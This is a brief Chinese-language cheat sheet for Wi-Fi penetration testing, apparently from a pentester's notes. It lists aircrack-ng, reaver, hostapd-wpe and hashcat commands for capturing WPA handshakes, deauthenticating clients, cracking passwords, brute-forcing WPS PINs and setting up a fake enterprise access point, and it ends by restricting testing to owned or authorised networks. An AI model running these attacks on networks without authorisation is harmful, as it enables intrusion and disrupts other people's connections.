# Wi-Fi

## 入口

先看加密方式：WPA2-PSK、WPA3、WPS、企业版。

```bash
airodump-ng wlan0mon
```

## 命令

| 目标 | 命令 |
|---|---|
| 扫描 | `airodump-ng wlan0mon` |
| 抓握手包 | `airodump-ng -c CH --bssid BSSID -w cap wlan0mon` |
| 强制重连 | `aireplay-ng -0 5 -a BSSID wlan0mon` |
| 破解 | `aircrack-ng -w rockyou.txt cap-01.cap` |
| WPS | `reaver -i wlan0mon -b BSSID -vv` |
| 企业版 | `hostapd-wpe` 起假 AP |

```bash
airmon-ng start wlan0
airodump-ng -c 6 --bssid BSSID -w cap wlan0mon
hcxdumptool -i wlan0mon -o dump.pcapng
hcxpcapngtool -o hash.hc22000 dump.pcapng
hashcat -m 22000 hash.hc22000 WORDLIST
```

## 判据

| 判据 | 通过标准 |
|---|---|
| 抓到握手 | `cap-01.cap` 含 EAPOL |
| 破解成功 | aircrack 出密码 |
| WPS PIN | reaver 出 PIN |

`airodump` 打出 `WPA handshake` 即抓到；`hashcat` 报 `Recovered` 才算破。

## 产出

BSSID + 加密方式 + 破解结果。

## 失败模式

| 现象 | 原因 | 处理 |
|---|---|---|
| 无握手 | 无客户端 | 等或强制重连 |
| 破解慢 | 字典小 | 换规则 |

PMF 开启时 deauth 无效；5G 信道没锁抓到空包；网卡芯片不支持监听。

## 边界

只测自有或授权网络。
